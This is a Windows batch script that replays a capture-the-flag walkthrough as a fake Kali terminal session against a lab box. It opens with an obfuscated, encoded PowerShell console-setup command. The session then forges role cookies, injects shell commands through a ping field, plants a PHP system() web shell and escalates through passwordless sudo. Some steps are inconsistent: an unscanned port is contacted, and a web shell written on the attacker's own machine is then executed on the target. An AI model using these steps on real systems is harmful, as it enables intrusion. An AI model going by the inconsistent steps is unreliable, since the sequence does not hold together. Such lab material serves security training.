@echo off
chcp 65001 >nul
setlocal DisableDelayedExpansion
title hazira@kali: ~
mode con: cols=120 lines=45 >nul 2>&1
color 0F
powershell -NoProfile -ExecutionPolicy Bypass -EncodedCommand CgB0AHIAeQAgAHsACgAgACAAJABzAGkAZwAgAD0AIABAACIACgBbAEQAbABsAEkAbQBwAG8AcgB0ACgAIgBrAGUAcgBuAGUAbAAzADIALgBkAGwAbAAiACwAIABTAGUAdABMAGEAcwB0AEUAcgByAG8AcgA9AHQAcgB1AGUAKQBdACAAcAB1AGIAbABpAGMAIABzAHQAYQB0AGkAYwAgAGUAeAB0AGUAcgBuACAASQBuAHQAUAB0AHIAIABHAGUAdABTAHQAZABIAGEAbgBkAGwAZQAoAGkAbgB0ACAAbgApADsACgBbAEQAbABsAEkAbQBwAG8AcgB0ACgAIgBrAGUAcgBuAGUAbAAzADIALgBkAGwAbAAiACwAIABTAGUAdABMAGEAcwB0AEUAcgByAG8AcgA9AHQAcgB1AGUAKQBdACAAcAB1AGIAbABpAGMAIABzAHQAYQB0AGkAYwAgAGUAeAB0AGUAcgBuACAAYgBvAG8AbAAgAEcAZQB0AEMAbwBuAHMAbwBsAGUATQBvAGQAZQAoAEkAbgB0AFAAdAByACAAaAAsACAAbwB1AHQAIAB1AGkAbgB0ACAAbQApADsACgBbAEQAbABsAEkAbQBwAG8AcgB0ACgAIgBrAGUAcgBuAGUAbAAzADIALgBkAGwAbAAiACwAIABTAGUAdABMAGEAcwB0AEUAcgByAG8AcgA9AHQAcgB1AGUAKQBdACAAcAB1AGIAbABpAGMAIABzAHQAYQB0AGkAYwAgAGUAeAB0AGUAcgBuACAAYgBvAG8AbAAgAFMAZQB0AEMAbwBuAHMAbwBsAGUATQBvAGQAZQAoAEkAbgB0AFAAdAByACAAaAAsACAAdQBpAG4AdAAgAG0AKQA7AAoAWwBTAHQAcgB1AGMAdABMAGEAeQBvAHUAdAAoAEwAYQB5AG8AdQB0AEsAaQBuAGQALgBTAGUAcQB1AGUAbgB0AGkAYQBsACwAIABDAGgAYQByAFMAZQB0AD0AQwBoAGEAcgBTAGUAdAAuAFUAbgBpAGMAbwBkAGUAKQBdACAAcAB1AGIAbABpAGMAIABzAHQAcgB1AGMAdAAgAEMATwBOAFMATwBMAEUAXwBGAE8ATgBUAF8ASQBOAEYATwBfAEUAWAAgAHsAIABwAHUAYgBsAGkAYwAgAHUAaQBuAHQAIABjAGIAUwBpAHoAZQA7ACAAcAB1AGIAbABpAGMAIAB1AGkAbgB0ACAAbgBGAG8AbgB0ADsAIABwAHUAYgBsAGkAYwAgAHMAaABvAHIAdAAgAGQAdwBGAG8AbgB0AFMAaQB6AGUAWAA7ACAAcAB1AGIAbABpAGMAIABzAGgAbwByAHQAIABkAHcARgBvAG4AdABTAGkAegBlAFkAOwAgAHAAdQBiAGwAaQBjACAAaQBuAHQAIABGAG8AbgB0AEYAYQBtAGkAbAB5ADsAIABwAHUAYgBsAGkAYwAgAGkAbgB0ACAARgBvAG4AdABXAGUAaQBnAGgAdAA7ACAAWwBNAGEAcgBzAGgAYQBsAEEAcwAoAFUAbgBtAGEAbgBhAGcAZQBkAFQAeQBwAGUALgBCAHkAVgBhAGwAVABTAHQAcgAsACAAUwBpAHoAZQBDAG8AbgBzAHQAPQAzADIAKQBdACAAcAB1AGIAbABpAGMAIABzAHQAcgBpAG4AZwAgAEYAYQBjAGUATgBhAG0AZQA7ACAAfQAKAFsARABsAGwASQBtAHAAbwByAHQAKAAiAGsAZQByAG4AZQBsADMAMgAuAGQAbABsACIALAAgAFMAZQB0AEwAYQBzAHQARQByAHIAbwByAD0AdAByAHUAZQApAF0AIABwAHUAYgBsAGkAYwAgAHMAdABhAHQAaQBjACAAZQB4AHQAZQByAG4AIABiAG8AbwBsACAAUwBlAHQAQwB1AHIAcgBlAG4AdABDAG8AbgBzAG8AbABlAEYAbwBuAHQARQB4ACgASQBuAHQAUAB0AHIAIABoACwAIABiAG8AbwBsACAAYgAsACAAcgBlAGYAIABDAE8ATgBTAE8ATABFAF8ARgBPAE4AVABfAEkATgBGAE8AXwBFAFgAIABmACkAOwAKACIAQAAKACAAIAAkAHQAIAA9ACAAQQBkAGQALQBUAHkAcABlACAALQBNAGUAbQBiAGUAcgBEAGUAZgBpAG4AaQB0AGkAbwBuACAAJABzAGkAZwAgAC0ATgBhAG0AZQAgAEsAIAAtAE4AYQBtAGUAcwBwAGEAYwBlACAAVwAgAC0AUABhAHMAcwBUAGgAcgB1AAoAIAAgACQAaAAgAD0AIAAkAHQAOgA6AEcAZQB0AFMAdABkAEgAYQBuAGQAbABlACgALQAxADEAKQAKACAAIAAkAG0AIAA9ACAAMAAKACAAIABbAHYAbwBpAGQAXQAkAHQAOgA6AEcAZQB0AEMAbwBuAHMAbwBsAGUATQBvAGQAZQAoACQAaAAsACAAWwByAGUAZgBdACQAbQApAAoAIAAgAFsAdgBvAGkAZABdACQAdAA6ADoAUwBlAHQAQwBvAG4AcwBvAGwAZQBNAG8AZABlACgAJABoACwAIAAkAG0AIAAtAGIAbwByACAANAApAAoAIAAgACQAZgAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAVwAuAEsAKwBDAE8ATgBTAE8ATABFAF8ARgBPAE4AVABfAEkATgBGAE8AXwBFAFgACgAgACAAJABmAC4AYwBiAFMAaQB6AGUAIAA9ACAAWwBSAHUAbgB0AGkAbQBlAC4ASQBuAHQAZQByAG8AcABTAGUAcgB2AGkAYwBlAHMALgBNAGEAcgBzAGgAYQBsAF0AOgA6AFMAaQB6AGUATwBmACgAJABmACkACgAgACAAJABmAC4ARgBhAGMAZQBOAGEAbQBlACAAPQAgACIAQwBvAG4AcwBvAGwAYQBzACIACgAgACAAJABmAC4AZAB3AEYAbwBuAHQAUwBpAHoAZQBZACAAPQAgADEAOAAKACAAIAAkAGYALgBGAG8AbgB0AEYAYQBtAGkAbAB5ACAAPQAgADUANAAKACAAIAAkAGYALgBGAG8AbgB0AFcAZQBpAGcAaAB0ACAAPQAgADQAMAAwAAoAIAAgAFsAdgBvAGkAZABdACQAdAA6ADoAUwBlAHQAQwB1AHIAcgBlAG4AdABDAG8AbgBzAG8AbABlAEYAbwBuAHQARQB4ACgAJABoACwAIAAkAGYAYQBsAHMAZQAsACAAWwByAGUAZgBdACQAZgApAAoAfQAgAGMAYQB0AGMAaAAgAHsAIAB9AAoA >nul 2>&1
set "E="
set "R=%E%[0m"
set "P=%E%[1;34m"
set "G=%E%[1;32m"
set "Y=%E%[1;33m"
set "RD=%E%[1;31m"
set "C=%E%[1;36m"
set "D=%E%[90m"
cls
<nul set /p "=%C%Kali GNU/Linux Rolling 2026.1  x86_64%R%"
echo.
<nul set /p "=%D%%R%"
echo.
<nul set /p "=%Y% target : 10.150.150.100   box: merry-go-round%R%"
echo.
<nul set /p "=%Y% flags  : FLAG73  FLAG74  FLAG75  FLAG76%R%"
echo.
echo.
goto :main
:wait
pause >nul
goto :eof
:main
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%nmap -sT -Pn -sV -p22,80,5000 10.150.150.100%R%
echo Starting Nmap 7.80 ^( https://nmap.org ^) at 2026-12-15 03:47 +08
echo Nmap scan report for 10.150.150.100
echo Host is up ^(0.18s latency^).
echo.
echo PORT     STATE SERVICE VERSION
echo 22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 ^(Ubuntu Linux; protocol 2.0^)
echo 80/tcp   open  http    Apache httpd 2.4.29 ^(^(Ubuntu^)^)
echo 5000/tcp open  http    Werkzeug httpd 1.0.1 ^(Python 3.6.9^)
echo Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%curl -s http://10.150.150.100:5000/%R%
echo ^<!DOCTYPE html^>
echo ^<html^>
echo ^<head^>
echo 	^<title^>Index^</title^>
echo ^</head^>
echo ^<body^>
echo 	^<form action="/authenticate" method="post"^>
echo 		^<!-- I like your curiosity... try harder! --^>
echo 		^<div class="container"^>
echo 			^<label for="uname"^>^<b^>Username^</b^>^</label^>
echo 			^<input type="text" placeholder="Enter Username" name="uname" ...^>
echo 			^<label for="psw"^>^<b^>Password^</b^>^</label^>
echo 			^<input type="password" placeholder="Enter Password" name="psw" ...^>
echo [...]
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%curl -s -d '' http://10.150.150.100:5000/authenticate%R%
echo HTTP/1.0 500 INTERNAL SERVER ERROR
echo Server: Werkzeug/1.0.1 Python/3.6.9
echo.
echo KeyError: 'uname'  // Werkzeug Debugger
echo.
echo   File "/home/twinkle/door/app.py", line 28, in authenticate
echo     user = request.form['uname']
echo     password = request.form['psw']
echo     if user == user_name and password == user_pass:
echo         resp = make_response^(redirect^(url_for^("landing"^)^)^)
echo         resp.set_cookie^(cookie_role, cookie_role_user^)
echo         return resp
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%nc 10.150.150.100 8834%R%
echo ^>^> eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiaXRzbWUiLCJwYXNzIjoiZWJkNTU2ZTZkZmM5OWRiZWQyOTY3NWNlMWM2YzY4ZTUifQ.brQ7vY1iKvbqnR7N7i3hm-IFYUDImnJKijGXhVz44cg
echo.
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%python3 -c "import base64,json; t='eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiaXRzbWUiLCJ...'; print^(json.loads^(base64.urlsafe_b64decode^(t.split^('.'^)[1]+'=='^)^)^)"%R%
echo {'user': 'itsme', 'pass': 'ebd556e6dfc99dbed29675ce1c6c68e5'}
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%echo -n sun ^| md5sum%R%
echo ebd556e6dfc99dbed29675ce1c6c68e5  -
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%echo -n 'john:user' ^| sha256sum%R%
echo 31aa122aadadc1507db5da71cc85fb1f943c931ce265e52e0544d52c7665c6ff  -
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%curl -s -H 'Cookie: role=31aa122aadadc1507db5da71cc85fb1f943c931ce265e52e0544d52c7665c6ff' http://10.150.150.100:5000/landing%R%
echo ^<h1^> Welcome john ^</h1^>
echo %RD%FLAG73=26ABDA36DFAE4CBA32ADB2DD5B53EFCFC60875C4%R%
echo.
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%echo -n 'john:admin' ^| sha256sum%R%
echo b7ea426b84a5a44ddeabcd2cdc0f6e42a4fd65be4756beeb5ebeb5cc73c23c06  -
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%curl -s -H 'Cookie: role=b7ea426b84a5a44ddeabcd2cdc0f6e42a4fd65be4756beeb5ebeb5cc73c23c06' http://10.150.150.100:5000/landing%R%
echo ^<h1^> Welcome Admin! ^</h1^>
echo ^<!-- Open sesame! --^>
echo ^<form action="/landing" method="post"^> ^<input name="target"^> ...^</form^>
echo %RD%FLAG74=BCE09F9895DED436359E935D0F77B1CDAE3CBC02%R%
echo.
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%curl -s -H 'Cookie: role=b7ea...c06' --data-urlencode 'target=127.0.0.1; id; hostname' http://10.150.150.100:5000/landing%R%
echo ^<h3^> Connectivity Result: ^</h3^>
echo PING 127.0.0.1 ^(127.0.0.1^) 56^(84^) bytes of data.
echo 64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.019 ms
echo --- 127.0.0.1 ping statistics ---
echo 1 packets transmitted, 1 received, 0%% packet loss
echo uid=1001^(twinkle^) gid=1002^(mundane^) groups=1002^(mundane^)
echo merry-go-round
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%cat /home/twinkle/flag76.txt%R%
echo %RD%FLAG76=342E17655889D42D4B90E3985BFFB53E6D2EE36F%R%
echo.
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%printf '%%s' '^<?php system^($_GET["c"]^); ?^>' ^> /var/www/html/x.php%R%
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%curl -s 'http://10.150.150.100/x.php?c=id'%R%
echo uid=1000^(happy^) gid=1000^(happy^) groups=1000^(happy^),4^(adm^),24^(cdrom^),27^(sudo^),30^(dip^),46^(plugdev^),108^(lxd^)
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%sudo -n -l%R%
echo User happy may run the following commands on merry-go-round:
echo     ^(ALL : ALL^) ALL
echo     ^(ALL^) NOPASSWD: ALL
call :wait
<nul set /p "=%P%┌──(hazira@kali)-[~]%R%"
echo.
<nul set /p "=%P%└─$ %R%"
echo %G%sudo -n cat /home/happy/flag75.txt%R%
echo %RD%FLAG75=384FA60682220A6AAA314E6A03059215D34A2225%R%
echo.
call :wait
<nul set /p "=%Y%── 4/4 flags captured ──%R%"
echo.
call :wait
exit /b 0
